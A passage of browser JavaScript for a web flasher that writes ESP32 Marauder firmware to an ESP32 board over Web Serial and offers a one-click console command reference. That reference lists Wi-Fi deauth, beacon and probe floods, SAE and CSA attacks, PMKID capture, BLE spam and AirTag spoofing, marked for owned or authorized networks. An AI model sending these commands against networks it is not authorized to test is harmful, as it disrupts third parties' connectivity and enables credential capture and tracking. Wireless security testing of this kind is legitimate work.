      if (!monitorConnected) { toast('Connect the Serial Console first'); return; }
      try { await writeLine(c.dataset.cmd); } catch (e) { toast(e.message); }
    });
  });

  // customize
  ['cfgName', 'cfgAppearanceCustom', 'cfgDuration', 'cfgSsid', 'cfgPass'].forEach((id) =>
    byId(id).addEventListener('input', renderCmdPreview));
  byId('cfgAppearance').addEventListener('change', () => {
    byId('cfgAppearanceCustom').style.display = byId('cfgAppearance').value === 'custom' ? 'block' : 'none';
    renderCmdPreview();
  });
  byId('cfgMode').addEventListener('change', renderCmdPreview);
  renderApPresets('');
  renderCmdPreview();

  // payloads
  loadPayloads();
  renderPayloadList();
  if (activePayloadId) selectPayload(activePayloadId);

  // environment check
  if (!navigator.serial) {
    byId('unsupportedWarning').style.display = 'block';
    byId('flashBtn').disabled = true;
    byId('monitorConnectBtn').disabled = true;
  }

  // marauder page
  initTickGauge('flashGaugeTicks');
  initTickGauge('marGaugeTicks');
  updateTickGauge('flash', 0, 'Idle');
  updateTickGauge('mar', 0, 'Idle');
  initGuidePanel();
  renderMarauderCommands();
  updateMarauderOffsets();
  if (!navigator.serial) {
    byId('marUnsupportedWarning').style.display = 'block';
    byId('marFlashBtn').disabled = true;
  }

  initLiveTiles();
});

/* ============================================================
   MARAUDER (ESP32-WROOM-32)
   Web Serial updater + ESP32 command reference for the
   ESP32 Marauder firmware by Just Call Me Koko (MIT licence).
   Only the classic ESP32 files are bundled: bootloader,
   partition table, boot_app0 and the OG Marauder application.
   ============================================================ */
const MARAUDER_DIR = 'firmware/marauder/esp32-wroom-32/';
const MARAUDER_OFFSETS = { boot: 0x1000, part: 0x8000, bootApp0: 0xE000, app: 0x10000 };
const MARAUDER_VERSION = 'v1.21.1 (OG Marauder · old_hardware)';

let marTransport = null;
let marLoader = null;
let marPort = null;

function marLog(msg) {
  const el = byId('marLog');
  if (!el) return;
  el.textContent = (el.textContent === 'Ready.' ? '' : el.textContent + '\n') + msg;
  el.scrollTop = el.scrollHeight;
}

function clearMarLog() {
  const el = byId('marLog');
  if (el) el.textContent = 'Ready.';
}

function marSetProgress(pct, msg) {
  const p = Math.max(0, Math.min(100, pct));
  const bar = byId('marProgressBar');
  const pctEl = byId('marProgressPercent');
  const st = byId('marProgressStatus');
  if (bar) bar.style.width = p + '%';
  if (pctEl) pctEl.textContent = p + '%';
  if (st && msg) st.textContent = msg;
  updateTickGauge('mar', p, msg || (st ? st.textContent : ''));
}

function updateMarauderOffsets() {
  const el = byId('marOffsetBox');
  if (!el) return;
  const o = MARAUDER_OFFSETS;
  el.textContent =
    `Offsets → bootloader 0x${o.boot.toString(16).toUpperCase()} · partition table 0x${o.part.toString(16).toUpperCase()} · boot_app0 0x${o.bootApp0.toString(16).toUpperCase()} · app 0x${o.app.toString(16).toUpperCase()}`;
}

async function loadMarauderFiles() {
  const names = ['bootloader.bin', 'partition-table.bin', 'boot_app0.bin', 'app.bin'];
  marLog(`[LOAD] ${MARAUDER_DIR}…`);
  const [boot, part, boot0, app] = await Promise.all(names.map((n) => fetchBinaryString(MARAUDER_DIR + n)));
  if (!app.length) throw new Error('Marauder app image is empty.');
  return { boot, part, boot0, app };
}

async function startMarauderFlash() {
  if (monitorConnected) { toast('Disconnect the Serial Console first'); return; }
  const baud = parseInt(byId('marBaud').value, 10);
  const erase = byId('marEraseCheck').checked;
  const o = MARAUDER_OFFSETS;
  const msg = `Flash ESP32 Marauder ${MARAUDER_VERSION} to ESP32-WROOM-32?\n\n` +
    `bootloader  → 0x${o.boot.toString(16).toUpperCase()}\n` +
    `partitions  → 0x${o.part.toString(16).toUpperCase()}\n` +
    `boot_app0   → 0x${o.bootApp0.toString(16).toUpperCase()}\n` +
    `application → 0x${o.app.toString(16).toUpperCase()}\n\n` +
    (erase ? 'FULL ERASE is enabled.\n\n' : '') +
    'Only flash a board you own.';
  if (!confirm(msg)) return;

  clearMarLog();
  marLog(`[INIT] ESP32-WROOM-32 · ${baud} baud · ${MARAUDER_VERSION}`);
  marSetProgress(3, 'Loading Marauder files…');

  try {
    const files = await loadMarauderFiles();
    marLog(`[READY] boot ${files.boot.length} B · part ${files.part.length} B · boot_app0 ${files.boot0.length} B · app ${files.app.length} B`);

    const { ESPLoader, Transport } = await getEsptool();
    const port = await ensurePort();
    if (!port) { marSetProgress(0, 'No port selected'); return; }
    marPort = port;
    byId('marFlashBtn').disabled = true;
    byId('marDisconnectBtn').disabled = false;

    marTransport = new Transport(port);
    marLoader = new ESPLoader({
      transport: marTransport,
      baudrate: baud,
      terminal: { clean: () => {}, writeLine: (d) => marLog(d), write: (d) => marLog(d) },
    });

    marLog('[CONNECT] Synchronizing with chip bootloader…');
    const chipDesc = await marLoader.main();
    marLog(`[DETECT] Chip: ${chipDesc}`);
    const det = (chipDesc || '').toUpperCase();
    if (det.includes('S3') || det.includes('C5') || det.includes('C3') || det.includes('C6')) {
      throw new Error(`Connected chip is ${chipDesc} — this Marauder image is for classic ESP32 only.`);
    }

    marLog('[FLASH] Writing Marauder…');
    marSetProgress(12, 'Writing…');
    await marLoader.writeFlash({
      fileArray: [
        { data: files.boot, address: o.boot },
        { data: files.part, address: o.part },
        { data: files.boot0, address: o.bootApp0 },
        { data: files.app, address: o.app },
      ],
      flashSize: 'keep',
      flashMode: 'keep',
      flashFreq: 'keep',
      eraseAll: erase,
      compress: true,
      reportProgress: (fileIndex, written, total) => {
        const weights = [0.02, 0.01, 0.02, 0.95];
        const bases = [12, 14, 15, 17];
        const pct = bases[fileIndex] + Math.floor((written / total) * weights[fileIndex] * 80);
        marSetProgress(Math.min(99, pct), `Writing part ${fileIndex + 1}/4 (${Math.floor((written / total) * 100)}%)…`);
      },
    });

    marLog('[DONE] Resetting into application mode…');
    await marLoader.after();
    await marTransport.disconnect();
    marPort = null;
    marSetProgress(100, 'Marauder flashed 🎉');
    marLog('✅ SUCCESS! ESP32 Marauder flashed.');
    marLog('Open the Serial Console at 115200 baud and press Enter for the Marauder CLI.');
  } catch (err) {
    marLog('❌ ERROR: ' + err.message);
    const hint = flashErrorHint(err.message);
    if (hint) marLog(hint);
    marSetProgress(0, 'Failed: ' + err.message);
  } finally {
    byId('marFlashBtn').disabled = false;
  }
}

async function disconnectMarauder() {
  if (marTransport) { try { await marTransport.disconnect(); } catch (e) {} }
  if (marPort) { try { await marPort.close(); } catch (e) {} }
  marPort = null;
  marTransport = null;
  marLoader = null;
  byId('marFlashBtn').disabled = false;
  byId('marDisconnectBtn').disabled = true;
  marLog('[DISCONNECT] Device released.');
}

/* command reference (classic ESP32 build, no SD card) */
const MARAUDER_COMMANDS = [
  { group: 'Wi-Fi scan / sniff', items: [
    ['scanall', 'Scan every channel for APs and stations'],
    ['sniffbeacon', 'Sniff beacon frames'],
    ['sniffprobe', 'Sniff probe requests'],
    ['sniffraw', 'Raw 802.11 packet sniff'],
    ['sniffdeauth', 'Sniff deauth frames'],
    ['sniffpmkid', 'Capture PMKIDs'],
    ['sniffpwn', 'Sniff pwnagotchi-style handshakes'],
    ['sniffmultissid', 'Sniff multi-SSID frames'],
    ['wardrive', 'Wardrive scan (GPS optional)'],
    ['foxhunt', 'Signal-strength fox hunt'],
    ['packetcount', 'Count packets by type'],
    ['stopscan', 'Stop the current scan'],
  ] },
  { group: 'Wi-Fi list / aux', items: [
    ['list -a', 'List scanned access points'],
    ['list -s', 'List scanned stations'],
    ['select -a 0', 'Select AP by index'],
    ['select -s 0', 'Select station by index'],
    ['info -a 0', 'Show AP details'],
    ['channel -s 6', 'Set the Wi-Fi channel'],
    ['clearlist', 'Clear the scan list'],
    ['randapmac', 'Randomize the AP MAC'],
    ['randstamac', 'Randomize the station MAC'],
  ] },
  { group: 'Attacks (own / authorized networks only)', items: [
    ['attack -t deauth', 'Deauth the selected targets'],
    ['attack -t beacon -r', 'Random beacon spam'],
    ['attack -t beacon -l', 'Beacon spam from the list'],
    ['attack -t beacon -a', 'Clone selected AP beacons'],
    ['attack -t probe', 'Probe request flood'],
    ['attack -t rickroll', 'Rickroll beacon'],
    ['attack -t badmsg', 'Bad-message attack'],
    ['attack -t sleep', 'Sleep attack'],
    ['attack -t sae', 'SAE attack'],
    ['attack -t csa', 'Channel-switch announcement'],
    ['attack -t quiet', 'Quiet attack'],
  ] },
  { group: 'Bluetooth', items: [
    ['sniffbt', 'Bluetooth sniff (choose type)'],
    ['blespam', 'BLE spam (choose type)'],
    ['spoofat', 'Spoof an AirTag'],
    ['findmy', 'Find My beacon'],
    ['sniffskim', 'Sniff card skimmers'],
  ] },
  { group: 'GPS (if a module is attached)', items: [
    ['gps', 'GPS data'],
    ['gpsdata', 'GPS data stream'],
    ['nmea', 'NMEA output'],
    ['gpspoi', 'GPS points of interest'],
    ['gpstracker', 'GPS tracker'],
  ] },
  { group: 'Settings / admin', items: [
    ['help', 'On-device command list'],
    ['settings', 'Show settings'],
    ['settings -r', 'Reset a setting'],
    ['led', 'LED control'],
    ['recon', 'Recon mode'],
    ['reboot', 'Restart the ESP32'],
  ] },
];

function selectGuideOs(os) {
  document.querySelectorAll('.os-tab').forEach((btn) => {
    const active = btn.dataset.os === os;
    btn.classList.toggle('active', active);
    btn.setAttribute('aria-selected', String(active));
  });
  document.querySelectorAll('.os-panel').forEach((panel) => {
    panel.classList.toggle('active', panel.id === 'guideOs-' + os);
  });
}

function copyGuideCmd(text, btn) {
  navigator.clipboard.writeText(text).then(() => {
    toast('Copied command');
    if (btn) {
      const prev = btn.textContent;
      btn.textContent = 'Copied';
      setTimeout(() => { btn.textContent = prev; }, 1400);
    }
  }).catch(() => toast('Clipboard unavailable'));
}

function resetGuideChecks() {
  document.querySelectorAll('#guideChecks input[type="checkbox"]').forEach((cb) => {
    cb.checked = false;
  });
}

function initGuidePanel() {
  const serialEl = byId('gtSerial');
  const secureEl = byId('gtSecure');
  const hostEl = byId('gtHost');

  if (serialEl) {
    const ok = Boolean(navigator.serial);
    serialEl.textContent = ok ? 'SUPPORTED' : 'UNAVAILABLE';
    serialEl.classList.toggle('is-ok', ok);
    serialEl.classList.toggle('is-err', !ok);
  }
  if (secureEl) {
    const ok = Boolean(window.isSecureContext);
    secureEl.textContent = ok ? 'HTTPS / LOCAL' : 'INSECURE';
    secureEl.classList.toggle('is-ok', ok);
    secureEl.classList.toggle('is-err', !ok);
  }

  const ua = (navigator.userAgent || '').toLowerCase();
  let os = 'win';
  let label = 'WINDOWS';
  if (ua.includes('mac')) { os = 'mac'; label = 'MACOS'; }
  else if (ua.includes('linux') && !ua.includes('android')) { os = 'linux'; label = 'LINUX'; }
  if (hostEl) hostEl.textContent = label;
  selectGuideOs(os);
}

function renderMarauderCommands() {
  const wrap = byId('marCmdList');
  if (!wrap) return;
  const f = byId('marCmdFilter');
  const q = (f && f.value ? f.value : '').trim().toLowerCase();
  wrap.innerHTML = MARAUDER_COMMANDS.map((g) => {
    const items = g.items.filter(([c, d]) => !q || c.toLowerCase().includes(q) || d.toLowerCase().includes(q));
    if (!items.length) return '';
    return `<div style="margin:10px 0 6px;font-weight:700;font-size:13px">${escapeHtml(g.group)}</div><div class="chips">` +
      items.map(([c, d]) => `<button class="chip" title="${escapeHtml(d)}" onclick="sendMarauderCmd('${c.replace(/'/g, "\\'")}')">${escapeHtml(c)}</button>`).join('') +
      '</div>';
  }).join('') || '<p class="mini-note">No command matches that filter.</p>';
}

async function sendMarauderCmd(cmd) {
  if (monitorConnected) {
    try { await writeLine(cmd); toast('Sent: ' + cmd); } catch (e) { toast(e.message); }
    return;
  }
  try { await navigator.clipboard.writeText(cmd); toast('Console not connected — copied: ' + cmd); }
  catch (e) { toast(cmd); }
}
